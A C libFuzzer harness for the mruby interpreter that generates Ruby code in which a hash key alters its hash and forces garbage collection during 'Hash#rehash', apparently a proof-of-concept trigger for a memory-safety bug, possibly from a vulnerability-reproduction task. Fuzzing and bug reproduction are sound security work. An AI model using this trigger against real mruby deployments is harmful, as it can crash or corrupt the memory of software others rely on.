#include <stdlib.h>
#include <string.h>
#include <mruby.h>
#include <mruby/compile.h>

extern void mrb_hash_set(mrb_state *mrb, mrb_value hash,
                         mrb_value key, mrb_value val);

int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {
    static const char prefix[] =
        "class RehashProbeKey\n"
        "  def initialize(payload, count)\n"
        "    @payload = payload\n"
        "    @count = count\n"
        "    @armed = false\n"
        "  end\n"
        "  def arm!\n"
        "    @payload = @payload + @payload\n"
        "    @armed = true\n"
        "  end\n"
        "  def hash\n"
        "    return 0 unless @armed\n"
        "    s = @payload.dup\n"
        "    i = 0\n"
        "    while i < @count\n"
        "      s = s + @payload\n"
        "      i += 1\n"
        "    end\n"
        "    GC.start\n"
        "    s.hash\n"
        "  end\n"
        "  def eql?(other)\n"
        "    equal?(other)\n"
        "  end\n"
        "end\n"
        "key = RehashProbeKey.new(\"";
    static const char middle[] = "\", ";
    static const char suffix[] =
        ")\n"
        "h = {}\n"
        "i = 0\n"
        "while i < 20\n"
        "  h[i] = i\n"
        "  i += 1\n"
        "end\n"
        "h[key] = 1\n"
        "key.arm!\n"
        "h.rehash\n"
        "h\n";
    static const char hex[] = "0123456789abcdef";

    char *code;
    char *variant;
    char *p;
    size_t payload_len, variant_capacity, i;
    unsigned int count;
    mrb_state *mrb;

    if (size < 1 || size == (size_t)-1) {
        return 0;
    }

    /* Preserve the reference target's exact mapping for the PoC. */
    code = (char *)malloc(size + 1);
    if (!code) return 0;
    memcpy(code, data, size);
    code[size] = '\0';

    payload_len = data[0];
    count = size > 1 ? data[1] : data[0];
    variant_capacity = sizeof(prefix) + payload_len * 4 +
                       sizeof(middle) + 3 + sizeof(suffix);
    variant = (char *)malloc(variant_capacity);
    if (variant) {
        p = variant;
        memcpy(p, prefix, sizeof(prefix) - 1);
        p += sizeof(prefix) - 1;

        for (i = 0; i < payload_len; ++i) {
            uint8_t byte = data[(i + 2) % size];
            *p++ = '\\';
            *p++ = 'x';
            *p++ = hex[byte >> 4];
            *p++ = hex[byte & 15];
        }

        memcpy(p, middle, sizeof(middle) - 1);
        p += sizeof(middle) - 1;
        if (count >= 100) *p++ = (char)('0' + count / 100);
        if (count >= 10) *p++ = (char)('0' + (count / 10) % 10);
        *p++ = (char)('0' + count % 10);
        memcpy(p, suffix, sizeof(suffix) - 1);
        p += sizeof(suffix) - 1;
        *p = '\0';

        mrb = mrb_open();
        if (mrb) {
            mrb_value hash = mrb_load_string(mrb, variant);
            if (mrb->exc == NULL) {
                /* Exercise a public Hash entry point on the rehashed,
                   fuzz-controlled container before replaying the PoC. */
                mrb_hash_set(mrb, hash,
                             mrb_int_value(mrb, (mrb_int)data[0]),
                             mrb_int_value(mrb, (mrb_int)count));
            }
            mrb_close(mrb);
        }
        free(variant);
    }

    mrb = mrb_open();
    if (mrb) {
        mrb_load_string(mrb, code);
        mrb_close(mrb);
    }
    free(code);
    return 0;
}